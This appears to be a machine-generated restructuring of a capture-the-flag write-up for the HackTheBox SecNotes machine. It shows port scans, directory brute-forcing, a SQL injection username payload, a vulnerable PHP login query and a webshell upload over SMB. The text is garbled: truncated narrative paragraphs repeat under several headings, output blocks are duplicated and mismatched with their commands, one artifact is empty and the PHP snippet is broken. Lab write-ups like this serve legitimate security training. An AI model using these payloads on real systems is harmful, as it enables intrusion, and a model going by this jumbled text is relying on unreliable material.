# SecNotes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-233464368DE45CD9`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/SecNotes/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/SecNotes/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox SecNotes machine, you'll learn: Exploiting second-order SQL injection, privilege escalation via WSL, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Concept

Welcome to my another writeup! In this HackTheBox SecNotes machine, you'll learn: Exploiting second-order SQL injection, privilege escalation via WSL, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Objective

Reproduce the documented solution for SecNotes and recover the flag.

## Prerequisites

- Install: sudo apt install cifs-utils; apt install smbclient

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

gobuster, nikto, burpsuite, curl, netcat, file, smbclient, impacket

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 3 ports are opened:

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|19:26:28(HKT)]
└> export RHOSTS={target_ip}    
┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|19:27:57(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT     STATE SERVICE      REASON  VERSION
80/tcp   open  http         syn-ack Microsoft IIS httpd 10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
| http-title: Secure Notes - Login
|_Requested resource was login.php
445/tcp  open  microsoft-ds syn-ack Windows 10 Enterprise 17134 microsoft-ds (workgroup: HTB)
8808/tcp open  http         syn-ack Microsoft IIS httpd 10.0
|_http-title: IIS Windows
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
Service Info: Host: SECNOTES; OS: Windows; CPE: cpe:/o:microsoft

### analysis: HTTP on Port 80

Adding a new host to /etc/hosts: Gobuster: Nikto: Home page: When we go to /, it'll redirect us to /login.php if not authenticated. Hmm... We can try to guess the admin credentials, like admin:admin: Nope. However, I noticed the output is: "No account found with that username." That being said, we can enumerate all usernames via different response. We can also try SQL injection to bypass the authentication: Nope... Uhh... Let's register an account?? When we're logged in, it'll redirect us to /ho

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|19:30:32(HKT)]
└> echo "$RHOSTS secnotes.htb" | sudo tee -a /etc/hosts
```

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|19:31:54(HKT)]
└> gobuster dir -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -u http://secnotes.htb/ -t 40 
[...]
/login.php            (Status: 200) [Size: 1223]
/register.php         (Status: 200) [Size: 1569]
/home.php             (Status: 302) [Size: 0] [--> login.php]
/contact.php          (Status: 302) [Size: 0] [--> login.php]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/auth.php             (Status: 500) [Size: 1208]
/.                    (Status: 302) [Size: 0] [--> login.php]
/db.php               (Status: 500) [Size: 1208]
/Login.php            (Status: 200) [Size: 1223]
/Register.php         (Status: 200) [Size: 1569]
/Contact.php          (Status: 302) [Size: 0] [--> login.php]
/change_pass.php      (Status: 302) [Size: 0] [--> login.php]
/DB.php               (Status: 500) [Size: 1208]
/Home.php             (Status: 302) [Size: 0] [--> login.php]
/LogOut.php           (Status: 
...
┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|19:27:00(HKT)]
└> nikto -h secnotes.htb
[...]
+ Server: Microsoft-IIS/10.0
+ /: Retrieved x-powered-by header: PHP/7.2.7.
+ /: The anti-c

### analysis: HTTP on Port 80 (command 2)

Adding a new host to /etc/hosts: Gobuster: Nikto: Home page: When we go to /, it'll redirect us to /login.php if not authenticated. Hmm... We can try to guess the admin credentials, like admin:admin: Nope. However, I noticed the output is: "No account found with that username." That being said, we can enumerate all usernames via different response. We can also try SQL injection to bypass the authentication: Nope... Uhh... Let's register an account?? When we're logged in, it'll redirect us to /ho

Documented artifact:
tyler'-- -

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|19:31:54(HKT)]
└> gobuster dir -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -u http://secnotes.htb/ -t 40 
[...]
/login.php            (Status: 200) [Size: 1223]
/register.php         (Status: 200) [Size: 1569]
/home.php             (Status: 302) [Size: 0] [--> login.php]
/contact.php          (Status: 302) [Size: 0] [--> login.php]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/auth.php             (Status: 500) [Size: 1208]
/.                    (Status: 302) [Size: 0] [--> login.php]
/db.php               (Status: 500) [Size: 1208]
/Login.php            (Status: 200) [Size: 1223]
/Register.php         (Status: 200) [Size: 1569]
/Contact.php          (Status: 302) [Size: 0] [--> login.php]
/change_pass.php      (Status: 302) [Size: 0] [--> login.php]
/DB.php               (Status: 500) [Size: 1208]
/Home.php             (Status: 302) [Size: 0] [--> login.php]
/LogOut.php           (Status: 
...
┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|19:27:00(HKT)]
└> nikto -h secnotes.htb
[...]
+ Server: Microsoft-IIS/10.0
+ /: Retrieved x-powered-by header: PHP/7.2.7.
+ /: The anti-c

### analysis: HTTP on Port 80 (command 3)

Adding a new host to /etc/hosts: Gobuster: Nikto: Home page: When we go to /, it'll redirect us to /login.php if not authenticated. Hmm... We can try to guess the admin credentials, like admin:admin: Nope. However, I noticed the output is: "No account found with that username." That being said, we can enumerate all usernames via different response. We can also try SQL injection to bypass the authentication: Nope... Uhh... Let's register an account?? When we're logged in, it'll redirect us to /ho

```php
<?php
if (isset($_POST['username']) && (isset($_POST['password'])))
{
    # Check user exist
    sql = 'SELECT * FROM user WHERE username=' . $_POST['username'] ';'

    # Check password is correct
    sql = 'SELECT * FROM user WHERE password=' . $_POST['password'] ';'
}
```

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|19:31:54(HKT)]
└> gobuster dir -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -u http://secnotes.htb/ -t 40 
[...]
/login.php            (Status: 200) [Size: 1223]
/register.php         (Status: 200) [Size: 1569]
/home.php             (Status: 302) [Size: 0] [--> login.php]
/contact.php          (Status: 302) [Size: 0] [--> login.php]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/auth.php             (Status: 500) [Size: 1208]
/.                    (Status: 302) [Size: 0] [--> login.php]
/db.php               (Status: 500) [Size: 1208]
/Login.php            (Status: 200) [Size: 1223]
/Register.php         (Status: 200) [Size: 1569]
/Contact.php          (Status: 302) [Size: 0] [--> login.php]
/change_pass.php      (Status: 302) [Size: 0] [--> login.php]
/DB.php               (Status: 500) [Size: 1208]
/Home.php             (Status: 302) [Size: 0] [--> login.php]
/LogOut.php           (Status: 
...
┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|19:27:00(HKT)]
└> nikto -h secnotes.htb
[...]
+ Server: Microsoft-IIS/10.0
+ /: Retrieved x-powered-by header: PHP/7.2.7.
+ /: The anti-c

### analysis: HTTP on Port 8808

iisstart.htm and iisstart.png file is for Microsoft IIS HTTP web server. According to our rustscan's result, port 8808 has the following output: From the HTTP title and server header, it's the Microsoft IIS HTTP web server. Home page: Just a default install page in IIS. Since we can access the \new-site share, we can try to upload stuff to it: We can upload files!! Can we access to the uploaded file? We can!!

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|21:25:17(HKT)]
└> echo 'hello?' > hello.txt
smb: \> put hello.txt
putting file hello.txt as \hello.txt (0.1 kb/s) (average 0.1 kb/s)
smb: \> dir
  .                                   D        0  Wed May 24 21:25:31 2023
  ..                                  D        0  Wed May 24 21:25:31 2023
  hello.txt                           A        7  Wed May 24 21:25:31 2023
  iisstart.htm                        A      696  Thu Jun 21 23:26:03 2018
  iisstart.png                        A    98757  Thu Jun 21 23:26:03 2018
```

**Expected:** 8808/tcp open  http         syn-ack Microsoft IIS httpd 10.0
|_http-title: IIS Windows
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE

### analysis: HTTP on Port 8808 (command 2)

iisstart.htm and iisstart.png file is for Microsoft IIS HTTP web server. According to our rustscan's result, port 8808 has the following output: From the HTTP title and server header, it's the Microsoft IIS HTTP web server. Home page: Just a default install page in IIS. Since we can access the \new-site share, we can try to upload stuff to it: We can upload files!! Can we access to the uploaded file? We can!!

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|21:25:59(HKT)]
└> curl http://secnotes.htb:8808/hello.txt
hello?
```

**Expected:** 8808/tcp open  http         syn-ack Microsoft IIS httpd 10.0
|_http-title: IIS Windows
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE

### exploitation: Initial Foothold

Armed with above information, we can upload an ASP webshell to gain Remote Code Execution (RCE) and get a reverse shell!! ASP webshell: Upload it: Access it: Wait... What?? "404 Not Found"?? Looks like we have to upload a reverse shell? According to HackTricks, we can the following test executable file extensions: Hmm... Let's test PHP as we saw there's a web application written in PHP: The reverse shell payload is generated from revshells.com: Setup a nc listener: Upload the PHP revere shell: T

Documented artifact:

**Expected:** PS C:\inetpub\new-site> cd c:\users\tyler\desktop\
PS C:\users\tyler\desktop> type user.txt
{Redacted}

### exploitation: Initial Foothold (command 2)

Armed with above information, we can upload an ASP webshell to gain Remote Code Execution (RCE) and get a reverse shell!! ASP webshell: Upload it: Access it: Wait... What?? "404 Not Found"?? Looks like we have to upload a reverse shell? According to HackTricks, we can the following test executable file extensions: Hmm... Let's test PHP as we saw there's a web application written in PHP: The reverse shell payload is generated from revshells.com: Setup a nc listener: Upload the PHP revere shell: T

```bash
smb: \> dir
  .                                   D        0  Wed May 24 21:32:57 2023
  ..                                  D        0  Wed May 24 21:32:57 2023
  iisstart.htm                        A      696  Thu Jun 21 23:26:03 2018
  iisstart.png                        A    98757  Thu Jun 21 23:26:03 2018

		7736063 blocks of size 4096. 3356044 blocks available
smb: \> put webshell.asp
putting file webshell.asp as \webshell.asp (4.6 kb/s) (average 4.6 kb/s)
smb: \> dir
  .                                   D        0  Wed May 24 21:35:00 2023
  ..                                  D        0  Wed May 24 21:35:00 2023
  iisstart.htm                        A      696  Thu Jun 21 23:26:03 2018
  iisstart.png                        A    98757  Thu Jun 21 23:26:03 2018
  webshell.asp                        A      496  Wed May 24 21:35:00 2023
```

**Expected:** PS C:\inetpub\new-site> cd c:\users\tyler\desktop\
PS C:\users\tyler\desktop> type user.txt
{Redacted}

### exploitation: Initial Foothold (command 3)

Armed with above information, we can upload an ASP webshell to gain Remote Code Execution (RCE) and get a reverse shell!! ASP webshell: Upload it: Access it: Wait... What?? "404 Not Found"?? Looks like we have to upload a reverse shell? According to HackTricks, we can the following test executable file extensions: Hmm... Let's test PHP as we saw there's a web application written in PHP: The reverse shell payload is generated from revshells.com: Setup a nc listener: Upload the PHP revere shell: T

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/SecNotes)-[2023.05.24|21:32:55(HKT)]
└> curl http://secnotes.htb:8808/webshell.asp

404 - File or directory not found.

Server Error

 
  404 - File or directory not found.
  The resource you are looking for might have been removed, had its name changed, or is temporarily unavailable.
```

**Expected:** PS C:\inetpub\new-site> cd c:\users\tyler\desktop\
PS C:\users\tyler\desktop> type user.txt
{Redacted}

### analysis: `secnotes\tyler` to `NT AUTHORITY\SYSTEM`

systeminfo: Nothing... Maybe it's blocked by something... Check tyler's privilege: Check local users: We can only see there's only 1 local user: tyler. Check listening ports: TCP port 3306, 5040, 33060 didn't exist during port scanning. Then, I enumerated scheduled tasks, weak service permissions, unquoted service paths, but nothing weird. Found MySQL database credentials: C:\Users directory: Found some weird directory: new, newsite, wayne. It seems like we can't access to those directories. In

```bash
PS C:\inetpub\new-site> systeminfo
PS C:\inetpub\new-site>
```

**Expected:** PS C:\inetpub\new-site> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:80             0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       888
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:3306           0.0.0.0:0              LISTENING       3084
  TCP    0.0.0.0:5040           0.0.0.0:0              LISTENING       5368
  TCP    0.0.0.0:8808           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:33060          0.0.0.0:0              LISTENING       3084
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       504
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       1088
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1384
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       1724
  TCP    0.0.0.0:49668          0.0.0.0:0 
...
PS C:\inetpub\new-site> gci -Recurse c:\users\tyler
[...]                                                                 
    Directory: C:\users\tyler\Desktop

Mode                LastWriteTim

### analysis: `secnotes\tyler` to `NT AUTHORITY\SYSTEM` (command 2)

systeminfo: Nothing... Maybe it's blocked by something... Check tyler's privilege: Check local users: We can only see there's only 1 local user: tyler. Check listening ports: TCP port 3306, 5040, 33060 didn't exist during port scanning. Then, I enumerated scheduled tasks, weak service permissions, unquoted service paths, but nothing weird. Found MySQL database credentials: C:\Users directory: Found some weird directory: new, newsite, wayne. It seems like we can't access to those directories. In

```bash
PS C:\inetpub\new-site> whoami /all

USER INFORMATION
----------------

User Name      SID
============== ==============================================
secnotes\tyler S-1-5-21-1791094074-1363918840-4199337083-1002

GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State
============================= ==================================== =======
SeShutdownPrivilege           Shut down the system                 Enabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled
SeUndockPrivilege             Remove computer from docking station Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Enabled
SeTimeZonePrivilege           Change the time zone                 Enabled
```

**Expected:** PS C:\inetpub\new-site> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:80             0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       888
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:3306           0.0.0.0:0              LISTENING       3084
  TCP    0.0.0.0:5040           0.0.0.0:0              LISTENING       5368
  TCP    0.0.0.0:8808           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:33060          0.0.0.0:0              LISTENING       3084
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       504
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       1088
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1384
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       1724
  TCP    0.0.0.0:49668          0.0.0.0:0 
...
PS C:\inetpub\new-site> gci -Recurse c:\users\tyler
[...]                                                                 
    Directory: C:\users\tyler\Desktop

Mode                LastWriteTim

### analysis: `secnotes\tyler` to `NT AUTHORITY\SYSTEM` (command 3)

systeminfo: Nothing... Maybe it's blocked by something... Check tyler's privilege: Check local users: We can only see there's only 1 local user: tyler. Check listening ports: TCP port 3306, 5040, 33060 didn't exist during port scanning. Then, I enumerated scheduled tasks, weak service permissions, unquoted service paths, but nothing weird. Found MySQL database credentials: C:\Users directory: Found some weird directory: new, newsite, wayne. It seems like we can't access to those directories. In

```bash
PS C:\inetpub\new-site> net user

User accounts for \\SECNOTES

-------------------------------------------------------------------------------
Administrator            DefaultAccount           Guest
tyler                    WDAGUtilityAccount
```

**Expected:** PS C:\inetpub\new-site> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:80             0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       888
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:3306           0.0.0.0:0              LISTENING       3084
  TCP    0.0.0.0:5040           0.0.0.0:0              LISTENING       5368
  TCP    0.0.0.0:8808           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:33060          0.0.0.0:0              LISTENING       3084
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       504
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       1088
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1384
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       1724
  TCP    0.0.0.0:49668          0.0.0.0:0 
...
PS C:\inetpub\new-site> gci -Recurse c:\users\tyler
[...]                                                                 
    Directory: C:\users\tyler\Desktop

Mode                LastWriteTim

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/SecNotes/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/SecNotes/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
